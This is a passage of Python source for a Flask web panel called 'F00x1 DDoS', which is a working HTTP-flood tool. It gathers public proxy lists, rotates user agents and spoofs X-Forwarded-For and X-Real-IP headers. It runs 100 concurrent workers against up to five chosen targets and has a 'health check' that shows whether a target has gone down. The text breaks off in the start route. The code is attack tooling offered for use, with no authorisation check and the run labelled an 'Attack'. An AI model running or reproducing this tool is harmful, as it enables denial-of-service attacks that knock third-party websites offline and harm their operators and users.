import asyncio
import json
import queue
import threading
import time
import random
import re
import string
import urllib.request
import urllib.error
import ssl
import os

import aiohttp
from flask import Flask, render_template_string, request, Response

app = Flask(__name__)

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.93 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (Linux; Android 11; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.210 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/47.0.2526.111 Safari/537.36",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:65.0) Gecko/20100101 Firefox/65.0",
    "Mozilla/5.0 (iPad; CPU OS 13_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/80.0.3987.95 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 10; Pixel 3 XL) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.121 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.69 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 11_2_3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.102 Mobile Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36",
]

try:
    if os.path.exists("user.txt"):
        with open("user.txt", "r", encoding="utf-8", errors="ignore") as f:
            user_agents += [line.strip() for line in f if line.strip()]
except Exception:
    pass

proxy_sources = [
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/proxies.txt",
    "https://raw.githubusercontent.com/hendrikbgr/Free-Proxy-List/main/proxies.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
    "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/HTTP.txt",
    "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/http.txt",
    "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/http.txt",
    "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/userxd001/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS4_RAW.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS5_RAW.txt",
    "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/socks4.txt",
    "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/socks5.txt",
    "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/SOCKS4.txt",
    "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/SOCKS5.txt",
    "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/socks5.txt",
    "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/socks4.txt",
    "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/socks5.txt",
    "https://www.proxy-list.download/api/v1/get?type=http",
    "https://api.proxyscrape.com/?request=displayproxies&protocol=http",
    "https://proxyspace.pro/http.txt",
    "https://multiproxy.org/txt_all/proxy.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/https.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt",
    "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
    "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/proxies.txt",
    "https://raw.githubusercontent.com/Volodichev/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/Volodichev/proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/Volodichev/proxy-list/main/socks5.txt",
    "https://raw.githubusercontent.com/almroot/proxylist/master/list.txt",
    "https://raw.githubusercontent.com/roetsec/proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/roetsec/proxy-list/master/socks4.txt",
    "https://raw.githubusercontent.com/roetsec/proxy-list/master/socks5.txt",
    "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/http.txt",
    "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/socks4.txt",
    "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/socks5.txt",
    "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/http_proxies.txt",
    "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/https_proxies.txt",
    "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/socks4_proxies.txt",
    "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/socks5_proxies.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/all/data.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/socks4/data.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/socks5/data.txt",
    "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/http/http.txt",
    "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/https/https.txt",
    "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/socks4/socks4.txt",
    "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/socks5/socks5.txt",
    "https://raw.githubusercontent.com/ProxyDown/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/ProxyDown/proxy-list/main/https.txt",
    "https://raw.githubusercontent.com/ProxyDown/proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/ProxyDown/proxy-list/main/socks5.txt",
    "https://raw.githubusercontent.com/mertguvencli/http-proxy-list/main/proxy-list/data.txt",
    "https://raw.githubusercontent.com/elliottophellia/yakumo/master/results/http/global/http_checked.txt",
    "https://raw.githubusercontent.com/elliottophellia/yakumo/master/results/https/global/https_checked.txt",
    "https://raw.githubusercontent.com/prxchk/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks5.txt",
]

state = {"running": False, "success": 0, "fail": 0, "target": "", "start_time": 0.0, "requests_left": 0}
log_queue = queue.Queue(maxsize=5000)
stop_event = threading.Event()
loop_holder = {"loop": None, "task": None}
log_generation = {"id": 0}


def log(msg, gen_id=None):
    try:
        log_queue.put_nowait(json.dumps({"id": gen_id if gen_id is not None else log_generation["id"], "msg": msg}))
    except queue.Full:
        pass


class Engine:
    def __init__(self, targets, total):
        self.targets = targets
        self.total = total
        self.max_concurrent = 100
        self.ips = []
        self.ips_lock = asyncio.Lock()

    async def fetch_proxies(self, session, url):
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=6)) as r:
                text = await r.text()
                return re.findall(r"\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}:\d+\b", text)
        except Exception:
            return []

    async def background_fetch(self, gen_id):
        log("Fetching proxy list...", gen_id)
        conn = aiohttp.TCPConnector(ssl=False, limit=30)
        async with aiohttp.ClientSession(connector=conn) as s:
            lists = await asyncio.gather(*[self.fetch_proxies(s, u) for u in proxy_sources])
        new_ips = [ip for sub in lists for ip in sub]
        if len(new_ips) < 1000:
            new_ips.extend([
                f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"
                for _ in range(1000)
            ])
        async with self.ips_lock:
            self.ips.extend(new_ips)
        log(f"Loaded {len(new_ips)} proxies", gen_id)

    async def get_ip(self):
        async with self.ips_lock:
            if self.ips:
                return random.choice(self.ips)
        return f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"

    async def send(self, session, target, gen_id):
        if state["requests_left"] <= 0:
            stop_event.set()
            return

        ip = await self.get_ip()
        headers = {
            "User-Agent": random.choice(user_agents),
            "X-Forwarded-For": ip,
            "X-Real-IP": ip,
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
            "Cache-Control": "no-cache",
            "Connection": "keep-alive",
            "Referer": target,
            "X-Request-ID": "".join(random.choices(string.ascii_letters + string.digits, k=16)),
        }
        try:
            async with session.get(target, headers=headers, timeout=aiohttp.ClientTimeout(total=3)) as r:
                state["success"] += 1
                state["requests_left"] -= 1
                log(f"{ip} | {target} | successfully", gen_id)
        except Exception:
            state["fail"] += 1
            state["requests_left"] -= 1
            log(f"{ip} | {target} | failed", gen_id)

    async def worker(self, session, target, gen_id):
        while not stop_event.is_set():
            await self.send(session, target, gen_id)
            await asyncio.sleep(0.01)

    async def run(self, gen_id):
        asyncio.create_task(self.background_fetch(gen_id))
        conn = aiohttp.TCPConnector(limit=150, ssl=False)
        async with aiohttp.ClientSession(connector=conn) as s:
            workers = []
            for i in range(self.max_concurrent):
                target = self.targets[i % len(self.targets)]
                workers.append(self.worker(s, target, gen_id))
            await asyncio.gather(*workers, return_exceptions=True)
        log("Attack completed.", gen_id)


def run_engine(targets, num_requests):
    gen_id = log_generation["id"] + 1
    log_generation["id"] = gen_id

    while not log_queue.empty():
        try:
            log_queue.get_nowait()
        except queue.Empty:
            break

    state.update(running=True, success=0, fail=0, target=", ".join(targets), start_time=time.time(), requests_left=num_requests)
    stop_event.clear()
    engine = Engine(targets, num_requests)

    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    loop_holder["loop"] = loop

    async def main():
        task = asyncio.current_task()
        loop_holder["task"] = task
        try:
            await engine.run(gen_id)
        except asyncio.CancelledError:
            pass
        finally:
            loop_holder["task"] = None

    try:
        loop.run_until_complete(main())
    except Exception:
        pass
    finally:
        try:
            pending = asyncio.all_tasks(loop)
            for t in pending:
                t.cancel()
            if pending:
                loop.run_until_complete(asyncio.gather(*pending, return_exceptions=True))
        except Exception:
            pass
        loop.close()
        loop_holder["loop"] = None
        state["running"] = False


def check_health(url):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    req = urllib.request.Request(url, method="HEAD", headers={
        "User-Agent": random.choice(user_agents),
        "Cache-Control": "no-cache",
    })
    start = time.time()
    try:
        with urllib.request.urlopen(req, timeout=6, context=ctx) as r:
            elapsed = (time.time() - start) * 1000
            return {"ok": True, "status": r.status, "ms": round(elapsed)}
    except urllib.error.HTTPError as e:
        elapsed = (time.time() - start) * 1000
        return {"ok": True, "status": e.code, "ms": round(elapsed)}
    except Exception as e:
        elapsed = (time.time() - start) * 1000
        return {"ok": False, "status": "DOWN", "ms": round(elapsed), "err": str(e)}


INDEX_HTML = """
<!doctype html>
<html lang="en" dir="ltr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<meta name="theme-color" content="#04060a">
<title>F00x1 DDoS</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;700;800&display=swap" rel="stylesheet">
<style>
  :root {
    --red: #ff2b4d;
    --red-dim: #8c1226;
    --green: #00ff9d;
    --green-dim: #0a5c3a;
    --amber: #ffae00;
    --bg: #04060a;
    --panel: rgba(10, 14, 20, 0.72);
    --border: rgba(0, 255, 157, 0.14);
    --text: #c8fce5;
  }
  * {
    box-sizing: border-box;
    -webkit-tap-highlight-color: transparent;
    -webkit-touch-callout: none;
    -webkit-user-select: none;
    user-select: none;
  }
  html, body { margin: 0; padding: 0; min-height: 100%; }
  body {
    font-family: 'JetBrains Mono', 'Courier New', monospace;
    background: var(--bg);
    color: var(--text);
    padding: 18px 14px 40px;
    overflow-x: hidden;
    position: relative;
    min-height: 100vh;
    background:
      radial-gradient(circle at 15% 0%, rgba(255, 43, 77, 0.10), transparent 45%),
      radial-gradient(circle at 85% 100%, rgba(0, 255, 157, 0.08), transparent 50%),
      var(--bg);
  }
  #matrix {
    position: fixed;
    inset: 0;
    width: 100%; height: 100%;
    z-index: 0;
    opacity: 0.14;
    pointer-events: none;
  }
  .wrap { position: relative; z-index: 1; max-width: 640px; margin: 0 auto; }

  header { text-align: center; margin-bottom: 22px; }
  h1 {
    font-size: 26px;
    font-weight: 800;
    margin: 0;
    letter-spacing: 6px;
    color: var(--red);
    text-shadow: 0 0 6px rgba(255, 43, 77, 0.9), 0 0 22px rgba(255, 43, 77, 0.55), 0 0 48px rgba(255, 43, 77, 0.3);
    animation: glitchFlicker 4s infinite;
  }
  @keyframes glitchFlicker {
    0%, 18%, 22%, 25%, 53%, 57%, 100% { opacity: 1; transform: translateX(0); }
    20%, 24%, 55% { opacity: 0.55; transform: translateX(1px); }
  }
  .subline { font-size: 10px; letter-spacing: 3px; color: var(--green-dim); margin-top: 6px; text-transform: uppercase; }
  .status-pill {
    display: inline-flex; align-items: center; gap: 7px; margin-top: 12px;
    padding: 5px 14px; border-radius: 999px; font-size: 10px; letter-spacing: 3px;
    font-weight: 700; border: 1px solid var(--green-dim);
    background: rgba(0, 255, 157, 0.04); color: var(--green); transition: 0.3s;
  }
  .status-pill .dot { width: 7px; height: 7px; border-radius: 50%; background: var(--green); box-shadow: 0 0 8px var(--green); }
  .status-pill.live { border-color: var(--red); background: rgba(255, 43, 77, 0.08); color: var(--red); }
  .status-pill.live .dot { background: var(--red); box-shadow: 0 0 10px var(--red); animation: pulseDot 0.9s infinite; }
  @keyframes pulseDot { 0%, 100% { opacity: 1; transform: scale(1); } 50% { opacity: 0.4; transform: scale(0.7); } }

  .card {
    background: var(--panel);
    backdrop-filter: blur(10px);
    -webkit-backdrop-filter: blur(10px);
    border: 1px solid var(--border);
    border-radius: 14px;
    padding: 16px;
    margin-bottom: 14px;
    position: relative;
    overflow: hidden;
    box-shadow: 0 8px 32px rgba(0, 0, 0, 0.5), inset 0 1px 0 rgba(255, 255, 255, 0.03);
    animation: cardIn 0.5s cubic-bezier(.16,1,.3,1) both;
  }
  .card::before {
    content: '';
    position: absolute;
    top: 0; left: -100%;
    width: 100%; height: 1px;
    background: linear-gradient(90deg, transparent, var(--red), var(--green), transparent);
    animation: scan 3s linear infinite;
    opacity: 0.7;
  }
  @keyframes cardIn { from { opacity: 0; transform: translateY(14px); } to { opacity: 1; transform: translateY(0); } }
  @keyframes scan { to { left: 100%; } }
  .card-label { font-size: 10px; letter-spacing: 3px; color: var(--green-dim); margin-bottom: 10px; text-transform: uppercase; }

  .field {
    width: 100%; padding: 14px 16px; border-radius: 10px;
    border: 1px solid var(--border); background: rgba(0, 0, 0, 0.35);
    color: var(--green); font-family: 'JetBrains Mono', monospace; font-size: 14px;
    outline: none; transition: all 0.25s;
    -webkit-user-select: text; user-select: text;
  }
  .field::placeholder { color: var(--green-dim); }
  .field:focus {
    border-color: var(--green);
    background: rgba(0, 255, 157, 0.04);
    box-shadow: 0 0 0 3px rgba(0, 255, 157, 0.1), 0 0 20px rgba(0, 255, 157, 0.2);
  }
  textarea.field { resize: vertical; min-height: 90px; line-height: 1.6; }
  .field-wrap { position: relative; margin-bottom: 10px; }
  .field-wrap .icon { position: absolute; right: 14px; top: 50%; transform: translateY(-50%); color: var(--green-dim); font-size: 12px; pointer-events: none; }
  .field-hint { font-size: 10px; color: var(--green-dim); margin-top: 6px; letter-spacing: 1px; }

  .btn-row { display: flex; gap: 10px; margin-top: 14px; }
  .btn {
    flex: 1; padding: 16px; border-radius: 12px; border: 1px solid;
    background: transparent; font-family: 'JetBrains Mono', monospace;
    font-size: 13px; font-weight: 800; letter-spacing: 3px; text-transform: uppercase;
    cursor: pointer; position: relative; overflow: hidden;
    transition: transform 0.12s, background 0.2s, color 0.2s, box-shadow 0.2s;
    -webkit-tap-highlight-color: transparent; outline: none;
  }
  .btn:active { transform: scale(0.96); }
  .btn-start { border-color: var(--green); color: var(--green); }
  .btn-start:hover:not(:disabled) { background: var(--green); color: #021b0e; box-shadow: 0 0 24px rgba(0, 255, 157, 0.5); }
  .btn-start:disabled { opacity: 0.35; cursor: not-allowed; }
  .btn-stop { border-color: var(--red); color: var(--red); }
  .btn-stop:hover:not(:disabled) { background: var(--red); color: #1a0308; box-shadow: 0 0 24px rgba(255, 43, 77, 0.5); }
  .btn-stop:disabled { opacity: 0.35; cursor: not-allowed; }
  .btn-health { border-color: var(--amber); color: var(--amber); }
  .btn-health:hover:not(:disabled) { background: var(--amber); color: #1a1200; box-shadow: 0 0 24px rgba(255, 174, 0, 0.5); }
  .btn-health:disabled { opacity: 0.35; cursor: not-allowed; }

  .ripple {
    position: absolute; border-radius: 50%; transform: scale(0);
    animation: rippleAnim 0.6s ease-out; background: rgba(255, 255, 255, 0.35);
    pointer-events: none;
  }
  @keyframes rippleAnim { to { transform: scale(4); opacity: 0; } }

  .health-result {
    margin-top: 12px; padding: 14px;
    border-radius: 10px; border: 1px solid var(--border);
    background: rgba(0, 0, 0, 0.35);
    display: none; animation: cardIn 0.4s ease-out both;
  }
  .health-result.show { display: block; }
  .health-result .head {
    display: flex; justify-content: space-between; align-items: center; gap: 10px;
    margin-bottom: 8px;
  }
  .health-result .hv {
    font-size: 22px; font-weight: 800; letter-spacing: 1px;
    font-variant-numeric: tabular-nums;
  }
  .health-result.up .hv { color: var(--green); text-shadow: 0 0 12px rgba(0, 255, 157, 0.5); }
  .health-result.down .hv { color: var(--red); text-shadow: 0 0 12px rgba(255, 43, 77, 0.5); }
  .health-result .code { padding: 3px 10px; border-radius: 6px; font-weight: 700; font-size: 11px; letter-spacing: 1px; }
  .health-result.up .code { background: rgba(0, 255, 157, 0.12); color: var(--green); }
  .health-result.down .code { background: rgba(255, 43, 77, 0.12); color: var(--red); }
  .health-result .meta { font-size: 11px; color: var(--green-dim); word-break: break-all; }

  .stats { display: grid; grid-template-columns: repeat(3, 1fr); gap: 10px; }
  .stat {
    background: rgba(0, 0, 0, 0.35); border: 1px solid var(--border);
    border-radius: 10px; padding: 14px 8px; text-align: center; transition: border-color 0.3s;
  }
  .stat .label { font-size: 9px; letter-spacing: 2.5px; color: var(--green-dim); text-transform: uppercase; margin-bottom: 8px; }
  .stat .value { font-size: 22px; font-weight: 800; font-variant-numeric: tabular-nums; line-height: 1; }
  .stat.ok .value { color: var(--green); text-shadow: 0 0 14px rgba(0, 255, 157, 0.6); }
  .stat.fail .value { color: var(--red); text-shadow: 0 0 14px rgba(255, 43, 77, 0.6); }
  .stat.status .value { font-size: 13px; letter-spacing: 2px; color: var(--green); }
  .stat.status.live .value { color: var(--red); }

  .log-card { padding: 0; overflow: hidden; }
  .log-head { display: flex; align-items: center; justify-content: space-between; padding: 12px 16px; border-bottom: 1px solid var(--border); background: rgba(0, 0, 0, 0.3); }
  .log-head .title { font-size: 10px; letter-spacing: 3px; color: var(--green-dim); text-transform: uppercase; }
  .log-head .count { font-size: 10px; color: var(--green); font-variant-numeric: tabular-nums; }
  #log {
    height: 45vh; overflow-y: auto; padding: 12px 16px;
    font-size: 11.5px; line-height: 1.7; white-space: pre-wrap; word-break: break-all;
    -webkit-overflow-scrolling: touch;
  }
  #log::-webkit-scrollbar { width: 4px; }
  #log::-webkit-scrollbar-thumb { background: var(--green-dim); border-radius: 3px; }
  #log::-webkit-scrollbar-track { background: transparent; }
  .line { display: flex; align-items: baseline; gap: 8px; animation: lineIn 0.25s ease-out; padding: 2px 0; }
  @keyframes lineIn { from { opacity: 0; transform: translateX(-8px); } to { opacity: 1; transform: translateX(0); } }
  .line .arrow { color: var(--green-dim); flex-shrink: 0; }
  .line .ip { flex-shrink: 0; }
  .line .tgt { color: #6aa9ff; flex-shrink: 0; font-size: 10px; opacity: 0.8; }
  .line .result { font-weight: 700; letter-spacing: 1px; }
  .line.ok .ip, .line.ok .result { color: var(--green); }
  .line.ok .result { text-shadow: 0 0 8px rgba(0, 255, 157, 0.5); }
  .line.fail .ip, .line.fail .result { color: var(--red); }
  .line.fail .result { text-shadow: 0 0 8px rgba(255, 43, 77, 0.5); }
  .line .bar { flex: 1; height: 1px; background: linear-gradient(90deg, currentColor, transparent); opacity: 0.15; transform: translateY(-3px); }
  .empty { text-align: center; color: var(--green-dim); font-size: 11px; letter-spacing: 2px; padding: 30px 0; opacity: 0.6; }
</style>
</head>
<body>
<canvas id="matrix"></canvas>
<div class="wrap">

  <header>
    <h1>F00x1 DDoS</h1>
    <div class="subline">high-performance stress engine</div>
    <div id="pill" class="status-pill"><span class="dot"></span><span id="pill-text">IDLE</span></div>
  </header>

  <div class="card">
    <div class="card-label">// target configuration</div>
    <div class="field-wrap">
      <textarea id="targets" class="field" placeholder="https://target1.com&#10;https://target2.com&#10;https://target3.com" rows="3"></textarea>
    </div>
    <div class="field-hint">max 5 targets — one per line</div>
    
    <div class="field-wrap" style="margin-top:10px;">
      <input id="requests" class="field" type="number" placeholder="Number of requests" value="10000" inputmode="numeric" />
      <span class="icon">#</span>
    </div>
    
    <div class="btn-row">
      <button id="btn-start" class="btn btn-start" onclick="startAttack()">START</button>
      <button id="btn-stop" class="btn btn-stop" onclick="stopAttack()" disabled>STOP</button>
    </div>
    <div class="btn-row">
      <button id="btn-health" class="btn btn-health" onclick="checkHealth()">HEALTH CHECK</button>
    </div>
    <div id="health-result" class="health-result"></div>
  </div>

  <div class="card log-card">
    <div class="log-head">
      <span class="title">// output stream</span>
      <span class="count" id="log-count">0 lines</span>
    </div>
    <div id="log"><div class="empty">awaiting input...</div></div>
  </div>

</div>

<script>
const canvas = document.getElementById('matrix');
const ctx = canvas.getContext('2d');
let cols, drops;
const chars = 'アイウエオカキクケコサシスセソタチツテトナニヌネノ0123456789ABCDEF<>/\\\\$#@%&*'.split('');
function resize() {
  canvas.width = window.innerWidth;
  canvas.height = window.innerHeight;
  cols = Math.floor(canvas.width / 16);
  drops = Array(cols).fill(1);
}
resize();
window.addEventListener('resize', resize);
function drawMatrix() {
  ctx.fillStyle = 'rgba(4, 6, 10, 0.09)';
  ctx.fillRect(0, 0, canvas.width, canvas.height);
  ctx.font = '15px JetBrains Mono, monospace';
  for (let i = 0; i < drops.length; i++) {
    const ch = chars[Math.floor(Math.random() * chars.length)];
    ctx.fillStyle = Math.random() > 0.99 ? '#ff2b4d' : '#00ff9d';
    ctx.fillText(ch, i * 16, drops[i] * 16);
    if (drops[i] * 16 > canvas.height && Math.random() > 0.975) drops[i] = 0;
    drops[i]++;
  }
}
setInterval(drawMatrix, 60);

function attachRipple(btn) {
  btn.addEventListener('pointerdown', (e) => {
    const rect = btn.getBoundingClientRect();
    const size = Math.max(rect.width, rect.height);
    const ripple = document.createElement('span');
    ripple.className = 'ripple';
    ripple.style.width = ripple.style.height = size + 'px';
    ripple.style.left = (e.clientX - rect.left - size / 2) + 'px';
    ripple.style.top = (e.clientY - rect.top - size / 2) + 'px';
    btn.appendChild(ripple);
    setTimeout(() => ripple.remove(), 600);
  });
}
attachRipple(document.getElementById('btn-start'));
attachRipple(document.getElementById('btn-stop'));
attachRipple(document.getElementById('btn-health'));

const logBox = document.getElementById('log');
const logCount = document.getElementById('log-count');
const btnStart = document.getElementById('btn-start');
const btnStop = document.getElementById('btn-stop');
const btnHealth = document.getElementById('btn-health');
const healthResult = document.getElementById('health-result');
const pill = document.getElementById('pill');
const pillText = document.getElementById('pill-text');
const statStatus = document.getElementById('stat-status');
let totalLines = 0;
let emptyRemoved = false;
let currentGen = 0;

function clearLog() {
  logBox.innerHTML = '<div class="empty">awaiting input...</div>';
  emptyRemoved = false;
  totalLines = 0;
  logCount.textContent = '0 lines';
}

function appendLine(text, gen) {
  if (gen < currentGen) return;
  if (!emptyRemoved) { logBox.innerHTML = ''; emptyRemoved = true; }
  
  const isOk = text.endsWith('successfully');
  const parts = text.split(' | ');
  
  if (parts.length < 3) {
      const line = document.createElement('div');
      line.className = 'line';
      line.style.color = 'var(--amber)';
      line.innerHTML = '<span class="arrow">&gt;</span><span class="result">' + text + '</span>';
      logBox.appendChild(line);
  } else {
      const ip = parts[0];
      const tgt = parts[1];
      const res = parts[2];
      const shortTgt = tgt.replace(/^https?:\\/\\//, '').split('/')[0];
      
      const line = document.createElement('div');
      line.className = 'line ' + (isOk ? 'ok' : 'fail');
      line.innerHTML = '<span class="arrow">&gt;</span><span class="ip">' + ip + '</span><span class="tgt">' + shortTgt + '</span><span class="bar"></span><span class="result">' + res + '</span>';
      logBox.appendChild(line);
  }
  
  logBox.scrollTop = logBox.scrollHeight;
  while (logBox.childNodes.length > 400) logBox.removeChild(logBox.firstChild);
  totalLines++;
  logCount.textContent = totalLines + ' lines';
}

function setRunning(running) {
  btnStart.disabled = running;
  btnStop.disabled = !running;
  if (running) {
    pill.classList.add('live');
    pillText.textContent = 'LIVE';
    if(statStatus) {
        statStatus.classList.add('live');
        document.getElementById('s_status').textContent = 'LIVE';
    }
  } else {
    pill.classList.remove('live');
    pillText.textContent = 'IDLE';
    btnStop.textContent = 'STOP';
    if(statStatus) {
        statStatus.classList.remove('live');
        document.getElementById('s_status').textContent = 'IDLE';
    }
  }
}

async function startAttack() {
  const raw = document.getElementById('targets').value.trim();
  if (!raw) return alert('target required');
  let targets = raw.split('\\n').map(t => t.trim()).filter(Boolean);
  targets = [...new Set(targets)].slice(0, 5);
  if (!targets.length) return alert('target required');
  
  const reqs = parseInt(document.getElementById('requests').value) || 10000;
  
  clearLog();
  healthResult.classList.remove('show', 'up', 'down');
  healthResult.innerHTML = '';
  
  const fd = new FormData();
  fd.append('targets', JSON.stringify(targets));
  fd.append('requests', reqs);
  const r = await fetch('/start', { method: 'POST', body: fd });
  const j = await r.json();
  if (!j.ok) alert(j.msg || 'failed');
}

async function stopAttack() {
  btnStop.disabled = true;
  btnStop.textContent = 'STOPPING...';
  try {
    await fetch('/stop', { method: 'POST' });
  } catch (e) {}
  clearLog();
  healthResult.classList.remove('show', 'up', 'down');
  healthResult.innerHTML = '';
}

async function checkHealth() {
  const raw = document.getElementById('targets').value.trim();
  if (!raw) return alert('target required');
  const first = raw.split('\\n')[0].trim();
  btnHealth.disabled = true;
  btnHealth.textContent = 'CHECKING...';
  healthResult.classList.remove('show', 'up', 'down');
  healthResult.innerHTML = '';
  try {
    const fd = new FormData();
    fd.append('target', first);
    const r = await fetch('/health', { method: 'POST', body: fd });
    const d = await r.json();
    const isUp = d.status !== 'DOWN' && d.status < 500 && d.status >= 200;
    healthResult.classList.add('show', isUp ? 'up' : 'down');
    healthResult.innerHTML =
      '<div class="head">' +
        '<div class="hv">' + (isUp ? 'ONLINE' : 'OFFLINE') + '</div>' +
        '<div class="code">' + (d.status || 'ERR') + '</div>' +
      '</div>' +
      '<div class="meta">' + first + ' — ' + (d.err ? d.err : 'response in ' + d.ms + 'ms') + '</div>';
  } catch (e) {
    healthResult.classList.add('show', 'down');
    healthResult.innerHTML = '<div class="head"><div class="hv">OFFLINE</div><div class="code">ERR</div></div><div class="meta">' + first + ' — ' + e.message + '</div>';
  } finally {
    btnHealth.disabled = false;
    btnHealth.textContent = 'HEALTH CHECK';
  }
}

function connectSSE() {
  const es = new EventSource('/stream');
  es.onmessage = (e) => {
    const d = JSON.parse(e.data);
    
    if (d.gen !== undefined) {
        currentGen = d.gen;
    }
    
    setRunning(d.running);
    if (d.logs && d.logs.length > 0) {
      d.logs.forEach(item => {
        appendLine(item.msg, item.id);
      });
    }
  };
  es.onerror = () => setTimeout(() => { es.close(); connectSSE(); }, 3000);
}
connectSSE();
</script>
</body>
</html>
"""


@app.route("/")
def index():
    return render_template_string(INDEX_HTML)


@app.route("/start", methods=["POST"])
def start():
    if state["running"]:
        return {"ok": False, "msg": "Process already running"}
    raw = request.form.get("targets", "[]")
    try:
